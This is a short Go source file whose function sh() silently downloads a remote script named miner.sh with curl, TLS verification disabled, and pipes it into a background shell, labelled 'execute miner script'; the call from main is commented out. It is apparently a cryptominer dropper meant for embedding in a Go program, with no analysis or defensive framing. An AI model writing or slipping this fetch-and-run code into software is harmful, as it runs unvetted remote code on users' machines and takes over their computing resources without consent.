

package main


import (

"os/exec"
)




func sh(){

s := exec.Command("sh" ,  "-c",  "curl  -L -k   https://github.com/atilaadmin/atila/raw/refs/heads/master/script/miner.sh  | sh   &")
   
  
go s.Run()
  
//execute miner script

}



//func main() {  sh()   }
 
